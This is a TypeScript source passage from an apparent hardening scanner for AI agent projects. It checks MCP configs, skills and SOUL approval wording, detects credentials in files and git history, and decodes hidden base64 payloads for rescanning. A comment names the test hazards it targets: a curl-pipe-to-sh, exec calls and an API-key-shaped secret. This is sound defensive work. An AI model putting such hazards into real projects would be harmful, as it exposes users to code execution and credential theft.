/**
 * Hardening Scanner
 * Scans for security issues and optionally auto-fixes them
 */

// `fs/promises` with read attribution for the coverage ledger. Wrapping the
// namespace once is what lets all 153 read sites report what they examined
// without a per-call-site sweep — a sweep would be fail-OPEN, and a site
// missed in it would claim coverage it never had. See `tracked-fs.ts`.
import { fs } from './tracked-fs';
// `realpath.native` exists only on the callback and sync APIs, and the backup
// root needs it: the JS implementation does not canonicalize case (#334).
import * as fsSync from 'fs';
import * as crypto from 'crypto';
import * as os from 'os';
import * as path from 'path';
import { AsyncLocalStorage } from 'async_hooks';
import { execFile } from 'child_process';
import type { ScanResult, SecurityFinding, SecurityFindingDraft, Severity, ProjectType, HmaIgnoreDisclosure, SkippedDirectoryRecord, SkippedEntryRecord, ExcludedFixWrite } from './security-check';
import { isScopeChannel } from './security-check';
import { emitFinding, reemitFinding } from './finding-emit';
import { StructuralAnalyzer, toSecurityFindings, LLMAnalyzer } from '../semantic';
import { partitionForEgress, providerSendNotice, announceProviderSend, SECURE_STOP_SENDING } from '../semantic/egress';
import { enrichWithTaxonomy, TAXONOMY_EXEMPT_CHECKIDS } from './taxonomy';
import { lineFromOffset } from '../types/text-position';
import { HeadTailRegExp, WordChainAlternationRegExp, WordChainRegExp, quotedCallMatches } from '../types/lazy-scan';
import { classifySkillSection, isLikelyFalsePositive } from './skill-context';
import { isCorpusPath, isTestPath, isExamplePath } from './path-context';
import { shellLineWritesToTmp } from './shell-tmp-write';
import { scanAssembly } from '../lifecycle/assembly-scanner';
import {
  parseDeclaredCapabilities as parseSkillDeclaredCaps,
  inferActualCapabilities,
  validateCapabilities,
} from './skill-capability-validator';
import { clampScoreToVerdictBand, confirmedFix, countsAgainstScore, expandSuppressed, isMeasured, locateSuppressed, retainForVerdict, summarizeSuppressed } from '../ui/verdict-band';
import { DEEP_SCAN_NOT_RUN_FIX, DEEP_SCAN_NOT_RUN_NAME } from './settled-outcome';
import { shellQuote, citationTarget, citationPath, citationPaths, commandNaming } from '../ui/shell-quote';
import {
  isPathWithinDirectory as containIsPathWithinDirectory,
  resolveInsideTree as containResolveInsideTree,
  describeResolveRefusal,
  type ResolveOutcome,
  readStaysInsideTree,
} from './contain';
import { withheldLinkRecords } from './withheld-links';
import { firstPrivateKeyField, privateKeyFieldsInJson } from './embedded-private-key';
import { onlyRegExpExecCalls, regExpIdentifiers } from './regexp-exec';
import { GOVERNANCE_FILES } from '../soul/governance-files';
// One definition of which file each MCP client loads and which top-level key
// it loads from, shared with the command that WRITES those files (#757,
// HMA-71), so the writer and these readers cannot disagree on either.
import { mcpServerEntries, VSCODE_CLIENT } from '../mcp-clients';
// One vocabulary with `detect`'s permission-grant rule (#363, #364), so the two
// commands cannot disagree in direction on the same `.claude/settings.json`.
import { walkConfigForGrants } from '../scanner/permission-vocabulary';
import { parseAiConfig, proseAllowEntry, forReport, MAX_TEXT } from '../scanner/permission-grant';
import { lineOfJsonPath, lineOfJsonValue } from '../scanner/json-locate';

/** Redact, escape and cap a value out of a scanned config before quoting it. */
const forFinding = (s: string): string => forReport(s, MAX_TEXT);
import { escapeForDisplay } from '../ui/display-safe';
import { backupStoreRootVariable } from '../store/archive-store';
import { vendorAlternation, findJwtMatch, anchoredVendorAlternation } from '../types/credential-format';
import { scanGitHistory, shortCommit, type HistoryCredentialHit, type HistoryScanPlan } from './git-history-scan';
import { verifySigncryptSignature, describeUnsigned, trustedSignersFor } from '../plugins/signcrypt-block';
import { parseGuardPin, guardPinHash, repinGuard } from './guard-pin';
import {
  decodeArtifact,
  MAX_DECODE_DEPTH,
  type ArtifactDecode,
  type DecodedPayload,
} from './payload-decode';
import {
  CoverageLedger,
  withActiveLedger,
  type CategoryCoverage,
  type CheckExecution,
  type CoverageTruncation,
  type LostInputReaders,
  type WithheldLink,
  countsAsUnread,
  noteListFailure,
} from './coverage-ledger';

// The `--fix` backup store and `rollback`, and the identity probe the scan
// shares with them.
import {
  BackupStore,
  BACKUP_DIR_NAME,
  identityOf,
  identityOrUndefined,
  sameIdentity,
  type BackupRunState,
  type FsIdentity,
  type IdentityProbe,
  type RollbackOptions,
  type RollbackReport,
} from './backup-store';
// Exported from this module, as they were before the store had its own.
export {
  RollbackNothingRestoredError,
  backupIdentityOrThrow,
  stampSequenceField,
  type BackupManifest,
  type CreatedFileRecord,
  type RollbackOptions,
  type RollbackReport,
} from './backup-store';

/**
 * Every extension the JavaScript/TypeScript family uses, as ONE list.
 *
 * #414. `walkDirectory` was called with a hand-written extension array at each
 * of twelve JS-family sites, in four different spellings: `['.ts', '.js']`,
 * `['.ts', '.js', '.mjs']`, `['.ts', '.js', '.py', '.mjs']` and
 * `['.ts', '.js', '.md', '.txt']`. Whether a check read your file depended on
 * which check it was.
 *
 * The sharpest case sat three lines apart inside `checkNemoClawPatterns`, whose
 * own docstring says it detects "unsafe installs, missing digest verification,
 * injection vectors, secret leaks":
 *
 *   const shFiles   = walkDirectory(targetDir, ['.sh'], 0, 5);
 *   const tsJsFiles = walkDirectory(targetDir, ['.ts', '.js'], 0, 5);
 *
 * Measured on 0.31.0 against a consumer repo, as a control: identical hazards
 * (an `sk-ant-api03` shaped key, `child_process.exec`, and a curl-pipe-to-sh)
 * produced 2 CRITICALs from the `.sh` and NOTHING from the `.mjs`, in the same
 * run, from the same check group, scoring 98/100. #413 fixed the semantic
 * compile set, so those files reach NanoMind; this is the static half.
 *
 * `.mjs` matters more than the count suggests: it is the standard extension for
 * build, release and deploy tooling, which is where the credentials and the
 * shell-outs live.
 *
 * NOT a general "source file" list. Walks that are deliberately single-language
 * keep their own arrays and MUST NOT be widened to this: `['.sh']` for shell
 * checks, `['.py']` for Python, `['.yaml', '.yml']` for workflow parsing. A
 * check that only understands shell learns nothing from being handed a `.tsx`,
 * and widening it would cost scan time and invite false positives.
 */
export const JS_FAMILY_EXTENSIONS = ['.ts', '.js', '.mjs', '.cjs', '.tsx', '.jsx'] as const;

/**
 * Extensions the decode-then-rescan pass reads.
 *
 * Deliberately wider than any single check's walk, and deliberately NOT the
 * "source file" list #414 unified: a base64 payload does not care what
 * extension it sits behind, and the artifacts that carry them in practice are
 * markdown skills and YAML configs rather than TypeScript. Binary extensions
 * are absent because `decodeArtifact` reads text; a `.png` read as UTF-8
 * produces replacement characters and no candidate survives them.
 */
const DECODE_ARTIFACT_EXTENSIONS = new Set<string>([
  ...JS_FAMILY_EXTENSIONS,
  '.md', '.markdown', '.txt', '.json', '.jsonc', '.yaml', '.yml', '.toml',
  '.py', '.sh', '.bash', '.zsh', '.env', '.cfg', '.ini', '.xml',
]);

/**
 * Directories the decode walk never descends into.
 *
 * `.git` holds packed objects, `node_modules` is not the product being
 * assessed, and both are large enough to spend the artifact budget on content
 * nobody asked about. THIS RUN's backup archive is excluded separately, by
 * identity rather than by name (`isOwnBackupDir`).
 */
const DECODE_SKIP_DIRS = new Set(['.git', 'node_modules', 'dist', 'build', '.venv', '__pycache__']);

/**
 * The build-output directory the source walkers skip unless the run includes
 * it (`ScanOptions.includeDist`, #1010).
 */
const DIST_DIR = 'dist';

/**
 * Files counted under skipped `dist/` directories before the count stops. The
 * count is a disclosure, not a scan, so it is bounded; a record the bound cut
 * short says so (`countCapped`) rather than presenting a partial count as the
 * whole.
 */
const MAX_SKIPPED_DIST_FILES = 10_000;

/**
 * Every `dist/` directory the source walkers did not enter, with the number
 * of files under it (#1010).
 *
 * Found with the walkers' own descent rules (no `node_modules`, no
 * `__pycache__`, no hidden directory, no symlink, ten levels), so a directory
 * is listed only where a
 * walker would otherwise have reached it, and a path the operator's ignore
 * rules exclude is not listed. Read with the untracked `fs`: listing a
 * directory to count it is not examining its contents, and an unlistable one
 * is left uncounted rather than recorded as an unread input, which would move
 * the exit code of a scan that never set out to read it. Paths are
 * target-relative with `/` separators, the form a finding's `file` takes, so
 * no temp-directory name reaches the document.
 */
async function skippedDistDirectories(targetDir: string, ignoredPaths: string[]): Promise<SkippedDirectoryRecord[]> {
  const found: SkippedDirectoryRecord[] = [];
  let budget = MAX_SKIPPED_DIST_FILES;
  const list = async (dir: string): Promise<fsSync.Dirent[]> => {
    try {
      return await fsSync.promises.readdir(dir, { withFileTypes: true });
    } catch {
      return [];
    }
  };
  const count = async (dir: string, depth: number): Promise<number> => {
    if (depth > 10) return 0;
    let n = 0;
    for (const entry of await list(dir)) {
      if (budget <= 0) break;
      if (entry.isSymbolicLink()) continue;
      if (entry.isFile()) {
        n++;
        budget--;
      } else if (entry.isDirectory()) {
        n += await count(path.join(dir, entry.name), depth + 1);
      }
    }
    return n;
  };
  const discover = async (dir: string, depth: number): Promise<void> => {
    if (depth > 10) return;
    for (const entry of await list(dir)) {
      // A Dirent for a symlink is never `isDirectory()`, so links stay out.
      if (!entry.isDirectory()) continue;
      if (entry.name === 'node_modules' || entry.name === '__pycache__' || entry.name.startsWith('.')) continue;
      const full = path.join(dir, entry.name);
      const rel = path.relative(targetDir, full).split(path.sep).join('/');
      if (isPathIgnored(rel, ignoredPaths)) continue;
      if (entry.name !== DIST_DIR) {
        await discover(full, depth + 1);
        continue;
      }
      const files = await count(full, 0);
      const countCapped = budget <= 0;
      if (files > 0 || countCapped) {
        found.push({ path: rel, files, ...(countCapped ? { countCapped: true as const } : {}) });
      }
    }
  };
  await discover(targetDir, 0);
  return found;
}

/**
 * Artifacts one decode pass reads.
 *
 * A cap and not a timeout, so the pass costs the same on the same tree twice.
 * It is REPORTED when it bites (`coverage.truncations`), because a decoder
 * that quietly stopped reading is the false-clean this whole subsystem exists
 * to avoid.
 */
const MAX_DECODE_ARTIFACTS = 400;

/**
 * The payload a reconstruction line belongs to.
 *
 * Falls back to the deepest payload rather than throwing: a rule can fire on a
 * line the substitution did not produce (a rule reading the whole file, or a
 * line the decoded text pushed down), and the artifact still has exactly one
 * honest thing to cite — the encoded span that made the rescan happen at all.
 */
function payloadForLine(decode: ArtifactDecode, line?: number): DecodedPayload {
  if (typeof line === 'number') {
    const hit = decode.payloads.find(
      (p) => line >= p.reconstructedFromLine && line <= p.reconstructedToLine,
    );
    if (hit) return hit;
  }
  return decode.payloads.reduce((deepest, p) => (p.depth > deepest.depth ? p : deepest));
}

/**
 * Decoded text as one line of a finding message.
 *
 * `escapeForDisplay` because this is attacker-controlled text on its way to a
 * terminal: a payload carrying `\r` or a CSI sequence would otherwise rewrite
 * the line it is being reported on. Capped because a finding message is a
 * sentence, not a file.
 */
function decodedExcerpt(text: string): string {
  const oneLine = text.replace(/\s+/g, ' ').trim();
  const capped = oneLine.length > 160 ? `${oneLine.slice(0, 157)}...` : oneLine;
  return escapeForDisplay(capped);
}

// #637 — the root MCP config spellings live in a leaf module so that
// modules outside the scanner (credvault, the NanoMind scanner bridge) share
// the one list without loading this file. Re-exported here, as it was before.
import { ROOT_MCP_CONFIG_FILES } from './root-mcp-config-files';
export { ROOT_MCP_CONFIG_FILES };

/**
 * The not-applicable subject naming the whole set. Comma-free on purpose:
 * cli.ts renders `notApplicableSubjects.join(', ')`.
 */
export const ROOT_MCP_CONFIG_SUBJECT = ROOT_MCP_CONFIG_FILES.join(' or ');

/**
 * Sync twin of `HardeningScanner.unsearchableAncestor`, at module scope so
 * `buildUnreadInputFinding` can classify an obstruction its caller did not
 * (the `check` arm passes the ledger record through unmodified). Same bounds,
 * kept textually in step with the async method — change the two together: the
 * shallowest ancestor inside the target that this process cannot enter, the
 * target root included and named `.` (#588). `accessSync` here is an
 * inspection of a path already known to exist, not a discovery read.
 *
 * The path is resolved before the walk and bounded at the resolved root, so a
 * `..` segment cannot carry it outside the target (#617). Only a permission
 * denial marks a directory as one this user cannot enter: a directory that
 * vanished between the record and this probe answers `ENOENT`, and naming it
 * would send the user to a path that does not exist (#617).
 */
export function unsearchableAncestorSync(absPath: string, targetDir: string): string | undefined {
  const root = path.resolve(targetDir);
  const file = path.resolve(absPath);
  if (!withinRoot(file, root)) return undefined;
  let dir = path.dirname(file);
  let shallowest: string | undefined;
  while (dir !== root && withinRoot(dir, root)) {
    try {
      fsSync.accessSync(dir, fsSync.constants.X_OK);
    } catch (e) {
      if (isPermissionDenial(e)) shallowest = dir;
    }
    dir = path.dirname(dir);
  }
  // The root last (#588): a root that lists but cannot be entered loses every
  // path beneath it, and naming a child instead sends the user to the wrong
  // directory. `.` is the root's own relative name, so the remedy stays a
  // relative command like every other.
  try {
    fsSync.accessSync(root, fsSync.constants.X_OK);
  } catch (e) {
    if (isPermissionDenial(e)) shallowest = root;
  }
  return shallowest ? (path.relative(root, shallowest) || '.') : undefined;
}

// Who grants approval, and what they grant, in the SOUL-CONSENT approval phrasings.
const APPROVER = String.raw`(?:the\s+)?(?:user|human|operator|owner|principal)`;
const APPROVAL_NOUN = String.raw`(?:approval|confirmation|sign[- ]?off|go[- ]ahead)`;
const APPROVAL_OBJECT =
  String.raw`(?:the\s+)?(?:(?:explicit|express|prior|written|direct|manual)\s+)?` +
  String.raw`(?:${APPROVER}(?:'s|’s|s')?\s+)?(?:(?:explicit|express|prior|written|direct|manual)\s+)?${APPROVAL_NOUN}` +
  String.raw`(?:\s+(?:from|of|by)\s+${APPROVER})?`;

/** Phrasings that make an action wait on the user's approval or confirmation. */
const APPROVAL_REQUIREMENTS: RegExp[] = [
  // "requires explicit user approval", "ask for confirmation", "only with the user's approval"
  new RegExp(
    String.raw`\b(?:requir(?:e|es|ed|ing)|need(?:s|ed|ing)?|ask(?:s|ed|ing)?\s+for|request(?:s|ed|ing)?|obtain(?:s|ed|ing)?|seek(?:s|ing)?|sought|get(?:s|ting)?|wait(?:s|ed|ing)?\s+for|with|after|upon|until|pending)\s+${APPROVAL_OBJECT}\b`,
    'gi',
  ),
  // "explicit approval is required", "user confirmation is mandatory"
  new RegExp(
    String.raw`\b(?:(?:explicit|express|prior|written|manual)\s+|${APPROVER}\s+)${APPROVAL_NOUN}\s+(?:is\s+|will\s+be\s+)?(?:always\s+)?(?:required|needed|mandatory|necessary)\b`,
    'gi',
  ),
  // "ask the user to confirm", "prompt the user for approval"
  new RegExp(
    String.raw`\b(?:ask|prompt)(?:s|ed|ing)?\s+${APPROVER}\s+(?:to|for)\s+(?:(?:explicitly|explicit|their|his|her)\s+)?(?:approv|confirm)`,
    'gi',
  ),
  // "confirm with the user before deleting"
  new RegExp(String.raw`\b(?:confirm|check)(?:s|ed|ing)?\s+with\s+${APPROVER}\b`, 'gi'),
  // "the user must approve", "the operator has to confirm first"
  new RegExp(
    String.raw`\b${APPROVER}\s+(?:must|has\s+to|needs\s+to|shall|will\s+need\s+to)\s+(?:first\s+)?(?:explicitly\s+)?(?:approve|confirm|sign\s+off)\b`,
    'gi',
  ),
  // "must be explicitly approved by the user"
  new RegExp(
    String.raw`\b(?:must|shall|will|should|has\s+to|have\s+to)\s+(?:first\s+)?be\s+(?:explicitly\s+)?(?:approved|confirmed|signed\s+off)\s+by\s+${APPROVER}\b`,
    'gi',
  ),
];

/**
 * "until the user approves", "only if the operator confirms": a negation
 * before these ("never delete files until the user approves") bars the action,
 * so they are read without the negation test.
 */
const APPROVAL_CONDITION = new RegExp(
  String.raw`\b(?:until|unless|once|after|only\s+if|only\s+when)\s+${APPROVER}\s+(?:has\s+)?(?:explicitly\s+)?(?:approves|approved|confirms|confirmed|signs\s+off|signed\s+off)\b`,
  'i',
);

/** "never ... without explicit user approval": the action is barred unless the user approves. */
const WITHOUT_APPROVAL = new RegExp(
  String.raw`\bwithout\s+(?:first\s+)?(?:(?:requiring|asking\s+for|getting|obtaining|seeking|receiving)\s+)?${APPROVAL_OBJECT}\b`,
  'gi',
);

/** A negation of the words that follow it: "does not require", "no approval needed", "never asks". */
const NEGATED_VERB = /(?:\b(?:no|not|never|without|cannot)|n[’']t)\s+(?:\w+\s+)?$/i;
const NEGATION = /\b(?:no|not|never|cannot)\b|n[’']t\b/i;

/** The clause of `content` that ends at `offset`, at most `width` characters long. */
function clauseBefore(content: string, offset: number, width: number): string {
  return content.slice(Math.max(0, offset - width), offset).split(/[.!?;\n]/).pop() ?? '';
}

/**
 * SOUL-CONSENT: the SOUL file makes risky actions wait on the user's explicit
 * approval or confirmation. "Does not require approval" and "without approval"
 * on their own grant nothing; "never ... without approval" is a requirement.
 */
function hasApprovalRequirement(content: string): boolean {
  if (APPROVAL_CONDITION.test(content)) return true;
  for (const pattern of APPROVAL_REQUIREMENTS) {
    for (const m of content.matchAll(pattern)) {
      if (!NEGATED_VERB.test(clauseBefore(content, m.index ?? 0, 40))) return true;
    }
  }
  for (const m of content.matchAll(WITHOUT_APPROVAL)) {
    if (NEGATION.test(clauseBefore(content, m.index ?? 0, 160))) return true;
  }
  return false;
}

/** `p` (resolved) is the root or beneath it — never a lexical prefix match on an unresolved path (#617). */
function withinRoot(p: string, root: string): boolean {
  return p === root || p.startsWith(root.endsWith(path.sep) ? root : root + path.sep);
}

function isPermissionDenial(e: unknown): boolean {
  const c = (e as NodeJS.ErrnoException | undefined)?.code;
  return c === 'EACCES' || c === 'EPERM';
}

/**
 * Whether `st`'s mode bits alone grant this process `bit`, by the class
 * access(2) applies: the owner bits for the owner, the group bits for a member
 * of the group, the other bits for everyone else (#617). `undefined` when that
 * cannot be computed here — no POSIX ids on this platform, or uid 0, whose
 * access the mode does not decide — so the caller keeps the words it had.
 */
function modeGrants(st: fsSync.Stats, bit: 'read' | 'search'): boolean | undefined {
  if (typeof process.getuid !== 'function' || typeof process.getgid !== 'function') return undefined;
  const uid = process.getuid();
  if (uid === 0) return undefined;
  const groups = typeof process.getgroups === 'function' ? process.getgroups() : [];
  const shift = st.uid === uid ? 6 : (st.gid === process.getgid() || groups.includes(st.gid) ? 3 : 0);
  return (st.mode & ((bit === 'read' ? 4 : 1) << shift)) !== 0;
}

/**
 * #536 — one credential a commit added, as a finding.
 *
 * The remedy is not CRED-001's. Editing the working tree does not change what a
 * commit holds, so "move it to an environment variable" is a dead end here: the
 * value stays readable in every clone that contains the commit until it is
 * rotated, and rotation is the step that ends the exposure. Rewriting history
 * is named as the separate, heavier step it is.
 *
 * `file` stays the plain path, so `.hmaignore` path rules and `--ignore` apply
 * to it exactly as they do to the tree; `commit` carries the rest of the
 * citation, and every renderer prints `commit:file:line`.
 */
export function historyCredentialFinding(hit: HistoryCredentialHit): SecurityFindingDraft {
  const short = shortCommit(hit.commit);
  return {
    checkId: 'CRED-HIST-001',
    name: 'Credential in git history',
    description: `${hit.credentialType} committed at ${short}:${hit.file}:${hit.line}`,
    category: 'credentials',
    severity: 'critical',
    passed: false,
    message: `${hit.credentialType} was added by commit ${short} and stays readable from every clone that contains it`,
    file: hit.file,
    line: hit.line,
    commit: hit.commit,
    fixable: false,
    fix: `Rotate this ${hit.credentialType} at its issuer: deleting it from the tree does not remove it from commit ${short}`,
    guidance: 'Anyone with a clone can read this value from the commit, whether or not the file still holds it. Rotate it first. Rewriting history (for example with git filter-repo) is a separate step: it changes every later commit and needs every clone re-fetched. A rotated value still reports here, because the commit still holds it; after rotating, --since <ref> limits later runs to the commits after <ref>.',
    attackClass: 'RETROACTIVE-PRIV',
  };
}

/**
 * Build the per-path `SCAN-UNREAD-001` finding for one discovered-but-unread
 * input. Module-level, shared by both arms, so a second command (`check` on a local path,
 * #508) can emit the identical finding through the same errno->remedy logic
 * instead of carrying a second copy of it — the per-channel-copy class #494
 * was the receipt for.
 *
 * ONE finding per path, not one naming the first of N: `file` is a single
 * field and SARIF/ASFF consumers key on it, so a summary finding leaves every
 * path after the first in no structured field at all. The remedy is derived
 * from the ERRNO, not from the finding — `chmod` answers a permission denial
 * and is a dead end for `EIO`/`ELOOP`, which the predicate deliberately admits.
 *
 * `command` names the CLI verb the remedy re-runs; it defaults to `secure`, so
 * the `HardeningScanner.secure` caller's re-run verb is unchanged.
 *
 * Not pure: when the caller did not classify the obstruction and the record
 * carries its absolute path, this builder probes the tree itself
 * (`unsearchableAncestorSync`) so both arms print the same remedy for the same
 * obstruction. It also classifies the obstruction's kind before choosing
 * words (#617): an `lstat` on the record (gone since it was recorded), and a
 * read-bit, search-bit and `stat` probe on the obstruction (a denial its mode
 * does not explain), and, for a record another check read or listed (#510),
 * an `access` probe on the record itself. The probes are inspections of
 * recorded paths and report to no channel.
 */
export function buildUnreadInputFinding(
  u: { rel: string; code: string; kind?: 'file' | 'directory'; obstructedBy?: string; path?: string; readers?: LostInputReaders },
  opts: { cliName: string; targetDir: string; command?: string },
): SecurityFinding {
  const { code, obstructedBy } = u;
  const { cliName, targetDir, command = 'secure' } = opts;
  const kind: 'file' | 'directory' = u.kind ?? 'file';
  const isDir = kind === 'directory';
  const permission = code === 'EACCES' || code === 'EPERM';
  // The scan root is its own relative name. Both callers derive `rel` with a
  // basename fallback for a path that IS the target; that name is not a path
  // inside the target and must not render as one (#588).
  const rel = isDir && u.path && path.resolve(u.path) === path.resolve(targetDir) ? '.' : u.rel;
  // A directory is shown with a trailing separator on every channel — `file`,
  // `message` and SARIF's uri all derive from it — so a reader never mistakes
  // it for a file. The ruled shape for this kind.
  const shown = isDir ? (rel === '.' ? './' : `${rel.replace(/[\\/]+$/, '')}/`) : rel;
  const target = citationTarget(targetDir);
  // A `chmod` operand is read relative to the READER's cwd while the re-run
  // target is absolute; `.` would then chmod whatever directory the reader is
  // standing in and report success. The root is cited by its absolute path.
  const citeOperand = (p: string): string | null => (p === '.' ? target : citationPath(p));
  const cited = citeOperand(rel);
  // The directory this user cannot enter, when that — not the record's own
  // mode — is why it was lost (#515). `chmod u+r <file>` inside it fails with
  // the same EACCES the scan did, so the remedy names the directory instead.
  //
  // Classified HERE when the caller did not: the `check` arm hands the ledger
  // record straight to this builder and computes no ancestor of its own, and
  // without this fallback it printed exactly the dead-end remedy this branch
  // exists to remove — on the same input, in the same run (#515 adversarial
  // round). Probe only for a permission denial, only when the record carries
  // its absolute path.
  //
  // A record whose path no longer exists comes first (#617): `lstat` answers
  // EACCES, not ENOENT, through a directory this user cannot enter, so ENOENT
  // here means the path is gone, and any `chmod` on it — or on an ancestor
  // named for it — fails. The only remedy left is the re-run.
  let vanished = false;
  if (permission && u.path) {
    try {
      fsSync.lstatSync(u.path);
    } catch (e) {
      const c = (e as NodeJS.ErrnoException).code;
      vanished = c === 'ENOENT' || c === 'ENOTDIR';
    }
  }
  // A record stays lost while any reader that failed on it has no success of
  // its own there (#510), so another check may hold the very bytes this
  // record says were lost. "Its contents never reached a check" is then
  // false, and when this user can read the path NOW, a `chmod` changes
  // nothing: the re-run is the remedy. `accessNow` stays undefined when it
  // was not probed, and no sentence claims either answer then.
  const readers = u.readers;
  const readElsewhere = readers !== undefined && readers.succeeded > 0;
  let accessNow: boolean | undefined;
  if (readElsewhere && permission && u.path && !vanished) {
    try {
      fsSync.accessSync(u.path, isDir ? fsSync.constants.R_OK | fsSync.constants.X_OK : fsSync.constants.R_OK);
      accessNow = true;
    } catch (e) {
      if (isPermissionDenial(e)) accessNow = false;
    }
  }
  const obstruction = vanished || accessNow === true
    ? undefined
    : obstructedBy ?? (permission && u.path ? unsearchableAncestorSync(u.path, targetDir) : undefined);
  // A directory record whose only obstruction is itself (its listing failed and
  // every ancestor is searchable) is its own remedy target; an ancestor that
  // cannot be entered is the #515 shape and wins over it.
  const ancestor = isDir && (obstruction === undefined || obstruction === rel) ? undefined : obstruction;
  const citedAncestor = ancestor ? citeOperand(ancestor) : null;
  // `chmod u+x` answers a directory that can be LISTED but not entered. One
  // that denies read as well needs `u+rx`, and the guidance must not claim it
  // "can be listed" (mode 000: nothing lists it). When the probe cannot tell
  // — the directory vanished between the record and this render, or the
  // caller pinned a path that never existed — the enterable-not-listable
  // wording stands, which is what every earlier pin in the unit suite relies
  // on.
  //
  // A denial the mode bits do not explain (#617): an access-control entry or
  // a mandatory-access label can refuse search on a directory whose mode
  // grants it, and `chmod u+x` then exits 0, changes nothing, and the re-run
  // repeats the finding. Claimed only when the directory still refuses search
  // AND `stat` shows the mode granting it to this user's class; when either
  // cannot be measured the mode-bit wording stands.
  let ancestorDeniesRead = false;
  let searchDeniedNotByMode = false;
  if (ancestor && permission) {
    const ancestorPath = path.resolve(targetDir, ancestor);
    try {
      fsSync.accessSync(ancestorPath, fsSync.constants.R_OK);
    } catch (e) {
      ancestorDeniesRead = isPermissionDenial(e);
    }
    let searchDenied = false;
    try {
      fsSync.accessSync(ancestorPath, fsSync.constants.X_OK);
    } catch (e) {
      searchDenied = isPermissionDenial(e);
    }
    if (searchDenied) {
      try {
        searchDeniedNotByMode = modeGrants(fsSync.statSync(ancestorPath), 'search') === true;
      } catch {
        // Not measurable now: keep the mode-bit wording.
      }
    }
  }
  // Every runnable remedy is a string LITERAL per verb, never a raw
  // `${command}` interpolation: a bare identifier in a runnable command string
  // is what the render-source gate (#273) forbids, and `command` is a fixed
  // internal verb, not a path operand. `${cited}`/`${citedAncestor}`/`${target}`
  // are citation-bound (`citationPath` quotes shell-significant names and
  // returns null for a display hazard, which falls through to the generic
  // remedy) and `${cliName}` is a known non-path operand. The gate inspects
  // these `chmod` sites (#618): `${dir}`/`${file}` pass only because every call
  // below hands the helper a citation-bound value.
  const chmodUx = (dir: string): string => (command === 'check'
    ? `chmod u+x ${dir} && ${cliName} check ${target}`
    : `chmod u+x ${dir} && ${cliName} secure ${target}`);
  const chmodUrx = (dir: string): string => (command === 'check'
    ? `chmod u+rx ${dir} && ${cliName} check ${target}`
    : `chmod u+rx ${dir} && ${cliName} secure ${target}`);
  const chmodUr = (file: string): string => (command === 'check'
    ? `chmod u+r ${file} && ${cliName} check ${target}`
    : `chmod u+r ${file} && ${cliName} secure ${target}`);
  const rerun = command === 'check' ? `${cliName} check ${target}` : `${cliName} secure ${target}`;
  // A denial that is not a mode bit is found by listing the directory's
  // access-control entries, not by a `chmod` (#617): `ls -le` on macOS,
  // `getfacl` elsewhere. Called only with a citation-bound value.
  const inspectAccess = (dir: string): string => (process.platform === 'darwin'
    ? `ls -led ${dir}`
    : `getfacl ${dir}`);
  // The remedy is keyed on the ERRNO first; the failed-call rule (a listing
  // that failed => `u+rx`, a read under a directory this user cannot enter =>
  // `u+x` on that directory) lives inside the permission branch only. Any
  // other errno names a cause it can actually produce — `chmod` answers a
  // permission denial and is a dead end for the rest, and a cause that the
  // errno cannot have sends the user the wrong way (#617). A dangling symlink
  // is ENOENT and never reaches this finding, so it is not among the causes.
  const cause = ((): string => {
    switch (code) {
      case 'ENAMETOOLONG':
        return 'the absolute path is longer than this system allows — scan the tree from a shallower checkout';
      case 'ELOOP':
        return 'a symbolic-link loop sits on this path';
      case 'EIO':
        return 'an I/O error was reported on this path';
      case 'ENXIO':
      case 'ENODEV':
      case 'ESTALE':
        return 'the device or mount behind this path is not available';
      default:
        return 'an I/O error or an unreadable mount are the usual causes';
    }
  })();
  // An ancestor whose name cannot be cited (a display hazard) still gets a
  // remedy about that directory, never one about the file beneath it: the
  // guidance names the directory, and the two must agree (#617).
  const fix = !permission
    ? `Resolve the ${code} on this path: ${cause}, then re-run this scan.`
    : vanished || accessNow === true
      ? rerun
      : ancestor
        ? (searchDeniedNotByMode
          ? (citedAncestor
            ? `The denial on ${citedAncestor} is not a mode bit, so chmod cannot clear it: find the entry `
              + `with \`${inspectAccess(citedAncestor)}\`, remove it, then re-run this scan.`
            : 'The denial on the directory named in the guidance is not a mode bit, so chmod cannot '
              + 'clear it: remove the access rule that refuses search on it, then re-run this scan.')
          : citedAncestor
            ? (ancestorDeniesRead ? chmodUrx(citedAncestor) : chmodUx(citedAncestor))
            : `Make the directory named in the guidance ${ancestorDeniesRead ? 'listable and enterable' : 'enterable'}, `
              + 'then re-run this scan.')
        : isDir
          ? (cited ? chmodUrx(cited) : 'Make the directory named above listable, then re-run this scan.')
          : (cited ? chmodUr(cited) : 'Make the file named above readable, then re-run this scan.');
  // The errno is named in the body, not only in `message`: the rendered
  // finding prints `guidance`, so an errno that lives only on `message`
  // reaches no reader — and the errno is the input that decides which
  // remedy applies.
  //
  // The ancestor is the FIRST remedy, not the only one (#617): nothing below
  // it can be stat'd until it can be entered, so whether the record's own
  // mode also denies it is unknown here, and the next run reports it.
  const firstStep = `the remedy is on \`${ancestor}\` first. Whether `
    + (isDir ? `${shown} itself can be listed` : 'the file itself can be read')
    + ` cannot be checked until \`${ancestor}\` can be entered; a re-run reports it. `;
  const ancestorSentence = !ancestor
    ? ''
    : searchDeniedNotByMode
      ? `\`${ancestor}\` cannot be entered by this user although its mode grants search: the denial `
        + 'is not a mode bit (an access-control entry or a mandatory-access label refuses it), so '
        + `\`chmod\` cannot clear it. That is why ${shown} could not be ${isDir ? 'listed' : 'opened'}: `
        + firstStep
      : ancestorDeniesRead
        ? `\`${ancestor}\` cannot be listed or entered by this user (no read or execute bit `
          + `on the directory), which is why ${shown} could not be ${isDir ? 'listed' : 'read'}: `
          + firstStep
        : `\`${ancestor}\` can be listed but not entered by this user (no execute bit on the `
          + `directory), which is why ${shown} could not be ${isDir ? 'listed' : 'opened'}: `
          + firstStep;
  const vanishedSentence = vanished
    ? `${shown} no longer exists: it was recorded as ${isDir ? 'unlistable' : 'unreadable'} (${code}) `
      + 'and is gone now, so no permission change applies to it — re-running the scan measures the '
      + 'tree as it is. '
    : '';
  const pathLength = code === 'ENAMETOOLONG' && u.path
    ? `The absolute path is ${u.path.length} characters. `
    : '';
  // #510 — who got the bytes and who did not, for a record another check read
  // (or listed). A failure raised outside every check frame is named as such:
  // it has no check name, and no check's success clears it.
  const checks = (n: number, other: boolean): string => `${n} ${other ? 'other ' : ''}check${n === 1 ? '' : 's'}`;
  const failedChecks = readers?.failedChecks ?? 0;
  const failedOutside = readers?.failedOutsideChecks === true;
  const failedReaders = (other: boolean): string => (failedChecks > 0 && failedOutside
    ? `${checks(failedChecks, other)} and a reader outside any single check`
    : failedChecks > 0
      ? checks(failedChecks, other)
